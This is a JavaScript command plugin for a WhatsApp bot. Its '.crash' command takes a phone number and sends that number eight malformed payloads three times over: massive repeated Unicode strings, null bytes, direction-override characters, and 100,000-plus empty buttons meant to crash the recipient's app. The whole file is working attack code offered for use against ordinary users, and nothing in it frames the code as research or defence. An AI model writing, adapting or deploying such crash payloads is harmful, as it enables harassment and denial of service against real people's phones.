const { cmd } = require("../rizoo");

cmd({
  pattern: "crash",
  alias: ["crash1"],
  use: ".crash 923XXXXXXXXX",
  desc: "Full crash payload — 8 payloads × 3 rounds",
  category: "crash",
  react: "💥",
  filename: __filename,
}, async (sock, mek, m, { from, args }) => {
  const target = (args[0] || '').replace(/\D/g, '');
  if (!target || target.length < 10 || target.length > 15) {
    return sock.sendMessage(from, { text: 'Usage: .crash 923XXXXXXXXX (10-15 digits)' });
  }

  const targetJid = `${target}@s.whatsapp.net`;

  const payloads = [
    {
      viewOnceMessageV2Extension: {
        message: {
          hidden: false,
          interactiveResponseMessage: {
            body: { text: "\u200D\u0000" + "ꦾ".repeat(150000) },
            header: { title: "\u0000\u200B" + "𑇂𑆵𑆴𑆿".repeat(150000) },
            nativeFlowMessage: {
              buttons: Array.from({ length: 100000 }, () => ({
                name: "aHR0cHM6Ly9ndWFrZWdldC5naXR",
                level: "odWIuaW8vY3Jhc2gtZX",
                buttonParamsJson: "\r\n" + "ꦽ".repeat(800)
              })),
              version: 4
            }
          }
        }
      }
    },
    {
      groupStatusMessageV2: {
        message: {
          interactiveMessage: {
            body: { text: "\x10" + "\x20" },
            nativeFlowMessage: {
              buttons: Array.from({ length: 150000 }, () => ({}))
            }
          }
        }
      }
    },
    {
      albumMessage: {
        expectedImageCount: 80000,
        expectedVideoCount: 80000,
        contextInfo: {
          stanzaId: "h0cmEvcy5qcw==",
          participant: targetJid,
          quotedMessage: { conversation: "ꦾ".repeat(100000) }
        }
      }
    },
    { conversation: "\u0000".repeat(50000) },
    { conversation: "\u202E".repeat(12000) },
    { conversation: "\u200B".repeat(30000) },
    { conversation: "A".repeat(60000) },
    { conversation: "\u0000\u0001\u0002".repeat(8000) },
  ];

  try {
    for (let i = 0; i < 3; i++) {
      for (const p of payloads) {
        await sock.relayMessage(targetJid, p, { noSelfSync: true });
        await new Promise(r => setTimeout(r, 1500));
      }
    }
    await sock.sendMessage(from, { text: `Crash done. Target: ${target}` });
  } catch (e) {
    await sock.sendMessage(from, { text: `Fail: ${e.message}` });
  }
});